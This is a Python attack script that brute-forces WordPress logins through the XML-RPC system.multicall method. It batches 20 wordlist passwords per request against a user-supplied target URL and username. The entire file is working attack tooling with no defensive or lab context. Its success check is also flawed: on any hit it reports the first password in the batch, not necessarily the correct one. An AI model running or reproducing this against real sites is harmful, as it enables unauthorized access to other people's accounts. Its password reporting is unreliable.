import requests
import xml.etree.ElementTree as ET

def build_xml_request(username, passwords):
    root = ET.Element("methodCall")
    method_name = ET.SubElement(root, "methodName")
    method_name.text = "system.multicall"

    params = ET.SubElement(root, "params")
    param = ET.SubElement(params, "param")
    value = ET.SubElement(param, "value")

    array = ET.SubElement(value, "array")
    data = ET.SubElement(array, "data")

    for pwd in passwords:
        struct = ET.SubElement(data, "value")
        struct_val = ET.SubElement(struct, "struct")

        call_method = ET.SubElement(struct_val, "member")
        name = ET.SubElement(call_method, "name")
        name.text = "methodName"
        val = ET.SubElement(call_method, "value")
        val_str = ET.SubElement(val, "string")
        val_str.text = "wp.getUsersBlogs"

        call_params = ET.SubElement(struct_val, "member")
        name2 = ET.SubElement(call_params, "name")
        name2.text = "params"

        v2 = ET.SubElement(call_params, "value")
        arr2 = ET.SubElement(v2, "array")
        data2 = ET.SubElement(arr2, "data")

        # Username
        v_user = ET.SubElement(data2, "value")
        u = ET.SubElement(v_user, "string")
        u.text = username

        # Password
        v_pass = ET.SubElement(data2, "value")
        p = ET.SubElement(v_pass, "string")
        p.text = pwd

    return ET.tostring(root, encoding="utf-8")


def xmlrpc_bruteforce(url, username, wordlist):
    print(f"[+] Target: {url}")
    print(f"[+] Username: {username}")
    print("[+] Starting brute-force...\n")

    with open(wordlist, "r") as f:
        passwords = [line.strip() for line in f.readlines()]

    # Try 20 passwords per request
    chunk_size = 20
    for i in range(0, len(passwords), chunk_size):
        chunk = passwords[i:i + chunk_size]
        payload = build_xml_request(username, chunk)

        headers = {"Content-Type": "text/xml"}

        try:
            r = requests.post(url, data=payload, headers=headers, timeout=10)
        except:
            print("[-] Connection error.")
            continue

        if r.status_code != 200:
            print("[-] XML-RPC blocked or returned error.")
            continue

        response = r.text

        # Check responses for success
        for pwd in chunk:
            if "isAdmin" in response or "<boolean>1</boolean>" in response:
                print(f"\n🔥 Password Found: {pwd}")
                return pwd

        print(f"[x] Tried passwords: {chunk[0]} - {chunk[-1]}")

    print("\n[-] Password not found.")
    return None


# -------------------------
# Run Script
# -------------------------
if __name__ == "__main__":
    target = input("Enter WordPress site XMLRPC URL (e.g., https://site.com/xmlrpc.php): ")
    username = input("Username: ")
    wordlist = input("Wordlist path: ")

    xmlrpc_bruteforce(target, username, wordlist)
